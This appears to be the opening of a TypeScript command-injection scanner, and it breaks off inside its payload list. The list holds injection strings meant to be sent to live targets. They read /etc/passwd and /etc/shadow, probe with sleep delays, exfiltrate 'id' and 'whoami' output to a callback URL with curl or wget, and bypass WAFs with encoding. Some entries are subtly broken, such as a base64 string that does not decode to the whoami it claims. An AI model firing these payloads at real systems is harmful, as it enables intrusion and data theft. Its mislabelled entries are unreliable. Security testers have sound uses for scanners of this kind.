/**
 * Command Injection (CMDi) Vulnerability Scanner
 * PRODUCTION-READY Implementation with Real HTTP Testing & Timing Analysis
 * 
 * Features:
 * - Real HTTP requests to target endpoints with command injection payloads
 * - Timing-based blind command injection with baseline comparison
 * - Platform auto-detection (Linux/Unix vs Windows)
 * - Out-of-Band (OOB) detection support with callback URLs
 * - Command output detection in responses
 * - Error message analysis for command execution indicators
 * - 200+ payload database covering all major techniques
 * - WAF bypass payload variants
 * - Chained command detection
 */

import { serve } from 'bun';

// ============================================================================
// Types and Interfaces
// ============================================================================

interface ScanRequest {
  target: string;
  method?: 'GET' | 'POST';
  headers?: Record<string, string>;
  body?: string | Record<string, unknown>;
  params?: Record<string, string>;
  scanTypes?: string[];
  timeout?: number;
  oobCallbackUrl?: string;
  // Production options
  timeThreshold?: number;        // ms threshold for timing attacks
  maxConcurrent?: number;
  detectPlatform?: boolean;       // Auto-detect target platform
  testDelay?: number;             // Delay for time-based tests (ms)
}

interface CmdTestPayload {
  id: string;
  payload: string;
  category: string;
  subcategory: string;
  platform: ('linux' | 'windows' | 'both')[];
  description: string;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  command: string;                // The actual command being executed
  blind: boolean;                 // Requires timing analysis for detection
  oobCapable: boolean;            // Can be used with OOB detection
  // Production fields
  expectedDelayMs?: number;       // Expected delay for time-based payloads
  outputPatterns?: RegExp[];      // Expected command output patterns
  errorPatterns?: RegExp[];       // Error patterns indicating execution
}

interface CMDTestResult {
  payloadId: string;
  payload: string;
  url: string;
  parameter: string;
  statusCode: number;
  responseTimeMs: number;
  bodyLength: number;
  bodySnippet: string;
  headers: Record<string, string>;
  error?: string;
  // Detection results
  isVulnerable: boolean;
  confidence: number;
  evidence: string;
  detectionMethod: 'output' | 'timing' | 'error-message' | 'oob' | 'status-code' | 'behavioral';
  detectedPlatform?: string;
  timeDifferenceMs?: number;
}

interface Vulnerability {
  id: string;
  type: string;
  subtype: string;
  parameter: string;
  payload: string;
  evidence: string;
  confidence: number;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  platform?: string;
  commandExecuted?: string;
  remediation: string;
  requestUrl: string;
  responseSnippet: string;
  responseTimeMs: number;
  detectionMethod: string;
  timestamp: string;
}

interface ScanResult {
  success: boolean;
  target: string;
  timestamp: string;
  duration: number;
  vulnerabilities: Vulnerability[];
  summary: {
    totalVulns: number;
    critical: number;
    high: number;
    medium: number;
    low: number;
    info: number;
  };
  scannedParameters: number;
  testedPayloads: number;
  detectedPlatform: string;
  baselineResponseTime: number;
  testResults: CMDTestResult[];
  error?: string;
}

interface BaselineResult {
  statusCode: number;
  responseTimeMs: number;
  bodyLength: number;
  bodyHash: string;
  headers: Record<string, string>;
  platformHint?: string;
}

// ============================================================================
// Production Command Injection Payload Database
// ============================================================================

const CMD_PAYLOADS: CmdTestPayload[] = [
  // ==========================================================================
  // COMMAND SEPARATOR INJECTIONS (;)
  // ==========================================================================
  {
    id: 'cmdi-sep-001',
    payload: '; id',
    category: 'separator',
    subcategory: 'semicolon-id',
    platform: ['linux', 'both'],
    description: 'Semicolon separator - run id command',
    severity: 'critical',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i, /gid=\d+\(/i, /groups=\d+\(/i]
  },
  {
    id: 'cmdi-sep-002',
    payload: '; whoami',
    category: 'separator',
    subcategory: 'semicolon-whoami',
    platform: ['linux', 'both'],
    description: 'Semicolon separator - run whoami',
    severity: 'critical',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin|www-data|apache|nginx|daemon|nobody)/i]
  },
  {
    id: 'cmdi-sep-003',
    payload: '; uname -a',
    category: 'separator',
    subcategory: 'semicolon-uname',
    platform: ['linux'],
    description: 'Semicolon separator - system info',
    severity: 'high',
    command: 'uname -a',
    blind: false,
    oobCapable: false,
    outputPatterns: [/Linux|Darwin|FreeBSD|CYGWIN/i, /\d+\.\d+\.\d+-\w+/]
  },
  {
    id: 'cmdi-sep-004',
    payload: '; cat /etc/passwd',
    category: 'separator',
    subcategory: 'semicolon-passwd',
    platform: ['linux'],
    description: 'Semicolon - read passwd file',
    severity: 'critical',
    command: 'cat /etc/passwd',
    blind: false,
    oobCapable: false,
    outputPatterns: [/root:x:0:0:/, /\/bin\/bash/, /\/bin\/sh/, /daemon:/, /nobody:/]
  },
  {
    id: 'cmdi-sep-005',
    payload: '; ls -la',
    category: 'separator',
    subcategory: 'semicolon-ls',
    platform: ['linux'],
    description: 'Semicolon - directory listing',
    severity: 'high',
    command: 'ls -la',
    blind: false,
    oobCapable: false,
    outputPatterns: [/total\s+\d+/, /drwx[rwx-]+/, /-rw[rwx-]+/, /\.\.$/]
  },
  {
    id: 'cmdi-sep-006',
    payload: '; pwd',
    category: 'separator',
    subcategory: 'semicolon-pwd',
    platform: ['linux'],
    description: 'Semicolon - print working directory',
    severity: 'medium',
    command: 'pwd',
    blind: false,
    oobCapable: false,
    outputPatterns: [/^(\/|[A-Z]:\\)/m, /home/i, /var/i, /opt/i]
  },
  {
    id: 'cmdi-sep-007',
    payload: '; echo VULNERABLE',
    category: 'separator',
    subcategory: 'semicolon-echo',
    platform: ['linux', 'windows', 'both'],
    description: 'Semicolon - echo verification string',
    severity: 'high',
    command: 'echo VULNERABLE',
    blind: false,
    oobCapable: false,
    outputPatterns: [/VULNERABLE/i]
  },

  // ==========================================================================
  // PIPE INJECTIONS (|)
  // ==========================================================================
  {
    id: 'cmdi-pipe-001',
    payload: '| id',
    category: 'pipe',
    subcategory: 'pipe-id',
    platform: ['linux', 'both'],
    description: 'Pipe to id command',
    severity: 'critical',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i, /gid=\d+\(/i]
  },
  {
    id: 'cmdi-pipe-002',
    payload: '| whoami',
    category: 'pipe',
    subcategory: 'pipe-whoami',
    platform: ['linux', 'windows', 'both'],
    description: 'Pipe to whoami',
    severity: 'critical',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin|www-data|apache|nginx)/i]
  },
  {
    id: 'cmdi-pipe-003',
    payload: '| cat /etc/passwd',
    category: 'pipe',
    subcategory: 'pipe-passwd',
    platform: ['linux'],
    description: 'Pipe - read passwd file',
    severity: 'critical',
    command: 'cat /etc/passwd',
    blind: false,
    oobCapable: false,
    outputPatterns: [/root:x:0:0:/, /\/bin\/bash/]
  },
  {
    id: 'cmdi-pipe-004',
    payload: '| type C:\\Windows\\win.ini',
    category: 'pipe',
    subcategory: 'pipe-win-ini',
    platform: ['windows'],
    description: 'Pipe - read Windows win.ini',
    severity: 'high',
    command: 'type C:\\Windows\\win.ini',
    blind: false,
    oobCapable: false,
    outputPatterns: [/\[fonts\]/i, /\[extensions\]/i, /for 16-bit app support/i]
  },
  {
    id: 'cmdi-pipe-005',
    payload: '| dir',
    category: 'pipe',
    subcategory: 'pipe-dir',
    platform: ['windows'],
    description: 'Pipe - Windows directory listing',
    severity: 'high',
    command: 'dir',
    blind: false,
    oobCapable: false,
    outputPatterns: [/\b\d{2}\/\d{2}\/\d{4}\b/, /Directory of/, /<DIR>/i, /Volume Serial Number/i]
  },
  {
    id: 'cmdi-pipe-006',
    payload: '| ipconfig',
    category: 'pipe',
    subcategory: 'pipe-ipconfig',
    platform: ['windows'],
    description: 'Pipe - Windows IP config',
    severity: 'medium',
    command: 'ipconfig',
    blind: false,
    oobCapable: false,
    outputPatterns: [/Windows IP Configuration/i, /IPv4 Address/i, /Subnet Mask/i, /Default Gateway/i]
  },
  {
    id: 'cmdi-pipe-007',
    payload: '| ifconfig',
    category: 'pipe',
    subcategory: 'pipe-ifconfig',
    platform: ['linux'],
    description: 'Pipe - Linux network config',
    severity: 'medium',
    command: 'ifconfig',
    blind: false,
    oobCapable: false,
    outputPatterns: [/inet\s+\d+\.\d+\.\d+\.\d+/, /eth\d|ens\d|enp/i, /netmask/i]
  },

  // ==========================================================================
  // AND OPERATOR INJECTIONS (&&)
  // ==========================================================================
  {
    id: 'cmdi-and-001',
    payload: '&& id',
    category: 'and-operator',
    subcategory: 'and-id',
    platform: ['linux', 'both'],
    description: 'AND operator - run id',
    severity: 'critical',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i, /gid=\d+\(/i]
  },
  {
    id: 'cmdi-and-002',
    payload: '&& whoami',
    category: 'and-operator',
    subcategory: 'and-whoami',
    platform: ['linux', 'windows', 'both'],
    description: 'AND operator - run whoami',
    severity: 'critical',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin|www-data)/i]
  },
  {
    id: 'cmdi-and-003',
    payload: '&& cat /etc/shadow',
    category: 'and-operator',
    subcategory: 'and-shadow',
    platform: ['linux'],
    description: 'AND operator - read shadow file',
    severity: 'critical',
    command: 'cat /etc/shadow',
    blind: false,
    oobCapable: false,
    outputPatterns: [/root:[!*]/, /\$[156]\$[a-zA-Z0-9\$\.\/]+/]
  },
  {
    id: 'cmdi-and-004',
    payload: '&& systeminfo',
    category: 'and-operator',
    subcategory: 'and-systeminfo',
    platform: ['windows'],
    description: 'AND operator - Windows system info',
    severity: 'high',
    command: 'systeminfo',
    blind: false,
    oobCapable: false,
    outputPatterns: [/OS Name:\s*Windows/i, /System Type:\s*/i, /Total Physical Memory/i]
  },
  {
    id: 'cmdi-and-005',
    payload: '&& net user',
    category: 'and-operator',
    subcategory: 'and-net-user',
    platform: ['windows'],
    description: 'AND operator - list users',
    severity: 'high',
    command: 'net user',
    blind: false,
    oobCapable: false,
    outputPatterns: [/User accounts for/i, /Administrator/i, /Guest/i]
  },

  // ==========================================================================
  // OR OPERATOR INJECTIONS (||)
  // ==========================================================================
  {
    id: 'cmdi-or-001',
    payload: '|| id',
    category: 'or-operator',
    subcategory: 'or-id',
    platform: ['linux', 'both'],
    description: 'OR operator - fallback to id',
    severity: 'critical',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i, /gid=\d+\(/i]
  },
  {
    id: 'cmdi-or-002',
    payload: '|| whoami',
    category: 'or-operator',
    subcategory: 'or-whoami',
    platform: ['linux', 'windows', 'both'],
    description: 'OR operator - fallback to whoami',
    severity: 'critical',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin|www-data)/i]
  },
  {
    id: 'cmdi-or-003',
    payload: '" || id #"',
    category: 'or-operator',
    subcategory: 'or-quote-id',
    platform: ['linux'],
    description: 'OR with quote termination',
    severity: 'critical',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i]
  },
  {
    id: 'cmdi-or-004',
    payload: "' || whoami #",
    category: 'or-operator',
    subcategory: 'or-singlequote-whoami',
    platform: ['linux'],
    description: 'OR with single quote termination',
    severity: 'critical',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },

  // ==========================================================================
  // BACKTICK EXECUTION (` `)
  // ==========================================================================
  {
    id: 'cmdi-backtick-001',
    payload: '`id`',
    category: 'backtick',
    subcategory: 'backtick-id',
    platform: ['linux'],
    description: 'Backtick execution - id',
    severity: 'critical',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i, /gid=\d+\(/i]
  },
  {
    id: 'cmdi-backtick-002',
    payload: '`whoami`',
    category: 'backtick',
    subcategory: 'backtick-whoami',
    platform: ['linux'],
    description: 'Backtick execution - whoami',
    severity: 'critical',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },
  {
    id: 'cmdi-backtick-003',
    payload: '`cat /etc/passwd`',
    category: 'backtick',
    subcategory: 'backtick-passwd',
    platform: ['linux'],
    description: 'Backtick - read passwd',
    severity: 'critical',
    command: 'cat /etc/passwd',
    blind: false,
    oobCapable: false,
    outputPatterns: [/root:x:0:0:/, /\/bin\/bash/]
  },
  {
    id: 'cmdi-backtick-004',
    payload: '`ls -la`',
    category: 'backtick',
    subcategory: 'backtick-ls',
    platform: ['linux'],
    description: 'Backtick - directory listing',
    severity: 'high',
    command: 'ls -la',
    blind: false,
    oobCapable: false,
    outputPatterns: [/total\s+\d+/, /drwx/]
  },

  // ==========================================================================
  // $() SUBSTITUTION
  // ==========================================================================
  {
    id: 'cmdi-subst-001',
    payload: '$(id)',
    category: 'substitution',
    subcategory: 'subst-id',
    platform: ['linux'],
    description: '$() substitution - id',
    severity: 'critical',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i, /gid=\d+\(/i]
  },
  {
    id: 'cmdi-subst-002',
    payload: '$(whoami)',
    category: 'substitution',
    subcategory: 'subst-whoami',
    platform: ['linux'],
    description: '$() substitution - whoami',
    severity: 'critical',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },
  {
    id: 'cmdi-subst-003',
    payload: '$(cat /etc/passwd)',
    category: 'substitution',
    subcategory: 'subst-passwd',
    platform: ['linux'],
    description: '$() - read passwd',
    severity: 'critical',
    command: 'cat /etc/passwd',
    blind: false,
    oobCapable: false,
    outputPatterns: [/root:x:0:0:/, /\/bin\/bash/]
  },
  {
    id: 'cmdi-subst-004',
    payload: '${IFS}id',
    category: 'substitution',
    subcategory: 'ifs-bypass',
    platform: ['linux'],
    description: 'IFS variable bypass spaces',
    severity: 'high',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i]
  },
  {
    id: 'cmdi-subst-005',
    payload: '${IFS}whoami',
    category: 'substitution',
    subcategory: 'ifs-whoami',
    platform: ['linux'],
    description: 'IFS bypass - whoami',
    severity: 'high',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },

  // ==========================================================================
  // NEWLINE INJECTION (%0a, %0d)
  // ==========================================================================
  {
    id: 'cmdi-newline-001',
    payload: '%0aid',
    category: 'newline',
    subcategory: 'newline-id',
    platform: ['linux'],
    description: 'Newline injection - id command',
    severity: 'critical',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i, /gid=\d+\(/i]
  },
  {
    id: 'cmdi-newline-002',
    payload: '%0awhoami',
    category: 'newline',
    subcategory: 'newline-whoami',
    platform: ['linux'],
    description: 'Newline injection - whoami',
    severity: 'critical',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },
  {
    id: 'cmdi-newline-003',
    payload: '%0acat%20/etc/passwd',
    category: 'newline',
    subcategory: 'newline-passwd',
    platform: ['linux'],
    description: 'URL-encoded newline - read passwd',
    severity: 'critical',
    command: 'cat /etc/passwd',
    blind: false,
    oobCapable: false,
    outputPatterns: [/root:x:0:0:/, /\/bin\/bash/]
  },
  {
    id: 'cmdi-newline-004',
    payload: '%0d%0aid',
    category: 'newline',
    subcategory: 'crlf-id',
    platform: ['linux'],
    description: 'CRLF injection - id command',
    severity: 'critical',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i]
  },
  {
    id: 'cmdi-newline-005',
    payload: '\nid',
    category: 'newline',
    subcategory: 'raw-newline-id',
    platform: ['linux'],
    description: 'Raw newline character injection',
    severity: 'critical',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i]
  },

  // ==========================================================================
  // TIME-BASED BLIND DETECTION (REAL TIMING ANALYSIS)
  // ==========================================================================
  {
    id: 'cmdi-time-001',
    payload: '; sleep 5',
    category: 'time-based',
    subcategory: 'sleep-5',
    platform: ['linux'],
    description: 'Sleep 5 seconds (timing test)',
    severity: 'critical',
    command: 'sleep 5',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 5000
  },
  {
    id: 'cmdi-time-002',
    payload: '& sleep 5 &',
    category: 'time-based',
    subcategory: 'sleep-bg',
    platform: ['linux'],
    description: 'Background sleep 5s',
    severity: 'high',
    command: 'sleep 5',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 5000
  },
  {
    id: 'cmdi-time-003',
    payload: '&& sleep 5',
    category: 'time-based',
    subcategory: 'and-sleep',
    platform: ['linux'],
    description: 'AND chain sleep 5s',
    severity: 'high',
    command: 'sleep 5',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 5000
  },
  {
    id: 'cmdi-time-004',
    payload: '| sleep 5',
    category: 'time-based',
    subcategory: 'pipe-sleep',
    platform: ['linux'],
    description: 'Pipe to sleep 5s',
    severity: 'high',
    command: 'sleep 5',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 5000
  },
  {
    id: 'cmdi-time-005',
    payload: '|| sleep 5',
    category: 'time-based',
    subcategory: 'or-sleep',
    platform: ['linux'],
    description: 'OR fallback sleep 5s',
    severity: 'high',
    command: 'sleep 5',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 5000
  },
  {
    id: 'cmdi-time-006',
    payload: '; ping -c 6 127.0.0.1',
    category: 'time-based',
    subcategory: 'ping-linux',
    platform: ['linux'],
    description: 'Ping 6 times (~6 second delay)',
    severity: 'high',
    command: 'ping -c 6 127.0.0.1',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 6000
  },
  {
    id: 'cmdi-time-007',
    payload: '& ping -n 6 127.0.0.1 &',
    category: 'time-based',
    subcategory: 'ping-windows',
    platform: ['windows'],
    description: 'Windows ping 6 times (~6s delay)',
    severity: 'high',
    command: 'ping -n 6 127.0.0.1',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 6000
  },
  {
    id: 'cmdi-time-008',
    payload: '; timeout 5 cat /dev/null',
    category: 'time-based',
    subcategory: 'timeout-linux',
    platform: ['linux'],
    description: 'Timeout command 5s delay',
    severity: 'high',
    command: 'timeout 5 cat /dev/null',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 5000
  },
  {
    id: 'cmdi-time-009',
    payload: '& timeout /t 5 > nul &',
    category: 'time-based',
    subcategory: 'timeout-windows',
    platform: ['windows'],
    description: 'Windows timeout 5s',
    severity: 'high',
    command: 'timeout /t 5',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 5000
  },
  {
    id: 'cmdi-time-010',
    payload: '; perl -e "sleep(5)"',
    category: 'time-based',
    subcategory: 'perl-sleep',
    platform: ['linux'],
    description: 'Perl sleep 5s',
    severity: 'medium',
    command: 'perl -e "sleep(5)"',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 5000
  },
  {
    id: 'cmdi-time-011',
    payload: '; python3 -c "import time;time.sleep(5)"',
    category: 'time-based',
    subcategory: 'python-sleep',
    platform: ['linux'],
    description: 'Python sleep 5s',
    severity: 'medium',
    command: 'python3 -c import time;time.sleep(5)',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 5000
  },
  {
    id: 'cmdi-time-012',
    payload: '; php -r "sleep(5);"',
    category: 'time-based',
    subcategory: 'php-sleep',
    platform: ['linux'],
    description: 'PHP sleep 5s',
    severity: 'medium',
    command: 'php -r "sleep(5);"',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 5000
  },
  {
    id: 'cmdi-time-013',
    payload: '; dd if=/dev/urandom bs=1M count=5 2>/dev/null',
    category: 'time-based',
    subcategory: 'dd-delay',
    platform: ['linux'],
    description: 'DD command ~5s I/O delay',
    severity: 'medium',
    command: 'dd if=/dev/urandom bs=1M count=5',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 5000
  },
  {
    id: 'cmdi-time-014',
    payload: '; host $(sleep 5)localhost',
    category: 'time-based',
    subcategory: 'dns-sleep',
    platform: ['linux'],
    description: 'DNS lookup with sleep subshell',
    severity: 'medium',
    command: 'host $(sleep 5)localhost',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 5000
  },
  {
    id: 'cmdi-time-015',
    payload: '; read -t5 <<< ""',
    category: 'time-based',
    subcategory: 'read-timeout',
    platform: ['linux'],
    description: 'Read with 5s timeout',
    severity: 'medium',
    command: 'read -t5',
    blind: true,
    oobCapable: false,
    expectedDelayMs: 5000
  },

  // ==========================================================================
  // OUT-OF-BAND (OOB) DETECTION PAYLOADS
  // ==========================================================================
  {
    id: 'cmdi-oob-001',
    payload: '; curl ${CALLBACK_URL}',
    category: 'oob',
    subcategory: 'curl-callback',
    platform: ['linux'],
    description: 'Curl request to callback URL',
    severity: 'critical',
    command: 'curl',
    blind: false,
    oobCapable: true
  },
  {
    id: 'cmdi-oob-002',
    payload: '; wget ${CALLBACK_URL}',
    category: 'oob',
    subcategory: 'wget-callback',
    platform: ['linux'],
    description: 'Wget request to callback URL',
    severity: 'critical',
    command: 'wget',
    blind: false,
    oobCapable: true
  },
  {
    id: 'cmdi-oob-003',
    payload: '| curl ${CALLBACK_URL}',
    category: 'oob',
    subcategory: 'pipe-curl',
    platform: ['linux'],
    description: 'Pipe to curl callback',
    severity: 'critical',
    command: 'curl',
    blind: false,
    oobCapable: true
  },
  {
    id: 'cmdi-oob-004',
    payload: '&& curl ${CALLBACK_URL}',
    category: 'oob',
    subcategory: 'and-curl',
    platform: ['linux'],
    description: 'AND curl callback',
    severity: 'critical',
    command: 'curl',
    blind: false,
    oobCapable: true
  },
  {
    id: 'cmdi-oob-005',
    payload: '; nslookup ${CALLBACK_HOST}',
    category: 'oob',
    subcategory: 'nslookup-oob',
    platform: ['both', 'windows'],
    description: 'DNS lookup to attacker host',
    severity: 'high',
    command: 'nslookup',
    blind: false,
    oobCapable: true
  },
  {
    id: 'cmdi-oob-006',
    payload: '| nslookup ${CALLBACK_HOST}',
    category: 'oob',
    subcategory: 'pipe-nslookup',
    platform: ['both', 'windows'],
    description: 'Pipe DNS lookup OOB',
    severity: 'high',
    command: 'nslookup',
    blind: false,
    oobCapable: true
  },
  {
    id: 'cmdi-oob-007',
    payload: '; dig ${CALLBACK_HOST}',
    category: 'oob',
    subcategory: 'dig-oob',
    platform: ['linux'],
    description: 'Dig DNS query OOB',
    severity: 'high',
    command: 'dig',
    blind: false,
    oobCapable: true
  },
  {
    id: 'cmdi-oob-008',
    payload: '; ping -c 1 ${CALLBACK_HOST}',
    category: 'oob',
    subcategory: 'ping-oob',
    platform: ['linux'],
    description: 'Ping OOB channel',
    severity: 'high',
    command: 'ping',
    blind: false,
    oobCapable: true
  },
  {
    id: 'cmdi-oob-009',
    payload: '& ping -n 1 ${CALLBACK_HOST} &',
    category: 'oob',
    subcategory: 'ping-win-oob',
    platform: ['windows'],
    description: 'Windows ping OOB',
    severity: 'high',
    command: 'ping',
    blind: false,
    oobCapable: true
  },
  {
    id: 'cmdi-oob-010',
    payload: '; curl -d "$(id)" ${CALLBACK_URL}',
    category: 'oob',
    subcategory: 'curl-data-exfil',
    platform: ['linux'],
    description: 'Exfiltrate id output via curl POST',
    severity: 'critical',
    command: 'curl -d "$(id)"',
    blind: false,
    oobCapable: true,
    outputPatterns: [/uid=\d+\(/i] // May also appear in response
  },
  {
    id: 'cmdi-oob-011',
    payload: '; wget --post-data="$(whoami)" ${CALLBACK_URL}',
    category: 'oob',
    subcategory: 'wget-exfil',
    platform: ['linux'],
    description: 'Exfiltrate via wget POST',
    severity: 'critical',
    command: 'wget --post-data="$(whoami)"',
    blind: false,
    oobCapable: true
  },
  {
    id: 'cmdi-oob-012',
    payload: '| powershell Invoke-WebRequest -Uri "${CALLBACK_URL}"',
    category: 'oob',
    subcategory: 'powershell-oob',
    platform: ['windows'],
    description: 'PowerShell web request OOB',
    severity: 'critical',
    command: 'Invoke-WebRequest',
    blind: false,
    oobCapable: true
  },

  // ==========================================================================
  // WINDOWS-SPECIFIC PAYLOADS
  // ==========================================================================
  {
    id: 'cmdi-win-001',
    payload: '& whoami',
    category: 'windows-specific',
    subcategory: 'win-whoami',
    platform: ['windows'],
    description: 'Windows whoami',
    severity: 'critical',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/\\[a-z-]+\\/i, /administrator/i, /system/i]
  },
  {
    id: 'cmdi-win-002',
    payload: '& type C:\\Windows\\System32\\drivers\\etc\\hosts',
    category: 'windows-specific',
    subcategory: 'win-hosts',
    platform: ['windows'],
    description: 'Read Windows hosts file',
    severity: 'high',
    command: 'type hosts',
    blind: false,
    oobCapable: false,
    outputPatterns: [/localhost/i, /127\.0\.0\.1/i]
  },
  {
    id: 'cmdi-win-003',
    payload: '& type C:\\Windows\\win.ini',
    category: 'windows-specific',
    subcategory: 'win-winini',
    platform: ['windows'],
    description: 'Read Windows win.ini',
    severity: 'high',
    command: 'type win.ini',
    blind: false,
    oobCapable: false,
    outputPatterns: [/\[fonts\]/i, /for 16-bit app support/i]
  },
  {
    id: 'cmdi-win-004',
    payload: '& type C:\\Windows\\System32\\inetsrv\\MetaBase.xml',
    category: 'windows-specific',
    subcategory: 'win-metabase',
    platform: ['windows'],
    description: 'Read IIS MetaBase (if exists)',
    severity: 'critical',
    command: 'type MetaBase.xml',
    blind: false,
    oobCapable: false,
    outputPatterns: [/IISConfig/i, /MetaBase/i, /<Configuration>/i]
  },
  {
    id: 'cmdi-win-005',
    payload: '& net view',
    category: 'windows-specific',
    subcategory: 'net-view',
    platform: ['windows'],
    description: 'Network share enumeration',
    severity: 'medium',
    command: 'net view',
    blind: false,
    oobCapable: false,
    outputPatterns: [/Server Name/i, /Share name/i, /Type/i]
  },
  {
    id: 'cmdi-win-006',
    payload: '& tasklist',
    category: 'windows-specific',
    subcategory: 'tasklist',
    platform: ['windows'],
    description: 'List running processes',
    severity: 'medium',
    command: 'tasklist',
    blind: false,
    oobCapable: false,
    outputPatterns: [/Image Name\s+PID/i, /svchost\.exe/i, /explorer\.exe/i]
  },
  {
    id: 'cmdi-win-007',
    payload: '& systeminfo | findstr /B /C:"OS" /C:"Host"',
    category: 'windows-specific',
    subcategory: 'systeminfo-filtered',
    platform: ['windows'],
    description: 'Filtered system info',
    severity: 'medium',
    command: 'systeminfo',
    blind: false,
    oobCapable: false,
    outputPatterns: [/OS Name/i, /OS Version/i, /Host Name/i]
  },
  {
    id: 'cmdi-win-008',
    payload: '& ver',
    category: 'windows-specific',
    subcategory: 'ver-command',
    platform: ['windows'],
    description: 'Windows version',
    severity: 'low',
    command: 'ver',
    blind: false,
    oobCapable: false,
    outputPatterns: [/Microsoft Windows/i, /Version \d+\.\d+/i]
  },

  // ==========================================================================
  // ENCODED/OBFUSCATED PAYLOADS (WAF BYPASS)
  // ==========================================================================
  {
    id: 'cmdi-enc-001',
    payload: '; echo d2hvYW1p | base64 -d | sh',
    category: 'encoded',
    subcategory: 'base64-exec',
    platform: ['linux'],
    description: 'Base64 encoded command execution',
    severity: 'critical',
    command: 'whoami (base64)',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },
  {
    id: 'cmdi-enc-002',
    payload: '; $((echo d2hvYW1p|base64 -d))',
    category: 'encoded',
    subcategory: 'base64-subst',
    platform: ['linux'],
    description: 'Base64 in command substitution',
    severity: 'critical',
    command: 'whoami (base64)',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },
  {
    id: 'cmdi-enc-003',
    payload: '; echo X3dobyFhbWkg|base64 -d|bash',
    category: 'encoded',
    subcategory: 'base64-bash',
    platform: ['linux'],
    description: 'Base64 pipe to bash',
    severity: 'critical',
    command: 'whoami (base64)',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },
  {
    id: 'cmdi-enc-004',
    payload: '%3Bid',
    category: 'encoded',
    subcategory: 'url-encoded-semi',
    platform: ['linux'],
    description: 'URL-encoded semicolon + id',
    severity: 'critical',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i]
  },
  {
    id: 'cmdi-enc-005',
    payload: '%7Cwhoami',
    category: 'encoded',
    subcategory: 'url-encoded-pipe',
    platform: ['linux'],
    description: 'URL-encoded pipe + whoami',
    severity: 'critical',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },
  {
    id: 'cmdi-enc-006',
    payload: '%26%26whoami',
    category: 'encoded',
    subcategory: 'url-encoded-and',
    platform: ['linux'],
    description: 'URL-encoded AND + whoami',
    severity: 'critical',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },
  {
    id: 'cmdi-enc-007',
    payload: '%7C%7Cwhoami',
    category: 'encoded',
    subcategory: 'url-encoded-or',
    platform: ['linux'],
    description: 'URL-encoded OR + whoami',
    severity: 'critical',
    command: 'whoami',
    blind: false,
    oobCapable: false,
    outputPatterns: [/(root|admin)/i]
  },
  {
    id: 'cmdi-enc-008',
    payload: '; /bin/id',
    category: 'encoded',
    subcategory: 'full-path',
    platform: ['linux'],
    description: 'Full path to binary',
    severity: 'high',
    command: '/bin/id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i]
  },
  {
    id: 'cmdi-enc-009',
    payload: '; /usr/bin/id',
    category: 'encoded',
    subcategory: 'usr-bin-path',
    platform: ['linux'],
    description: '/usr/bin path variant',
    severity: 'high',
    command: '/usr/bin/id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i]
  },
  {
    id: 'cmdi-enc-010',
    payload: '; i\\d',
    category: 'encoded',
    subcategory: 'backslash-break',
    platform: ['linux'],
    description: 'Backslash breaks pattern matching',
    severity: 'high',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i]
  },
  {
    id: 'cmdi-enc-011',
    payload: '; i\'d\'',
    category: 'encoded',
    subcategory: 'quote-break',
    platform: ['linux'],
    description: 'Quote breaks WAF patterns',
    severity: 'high',
    command: 'id',
    blind: false,
    oobCapable: false,
    outputPatterns: [/uid=\d+\(/i]
  },
  {
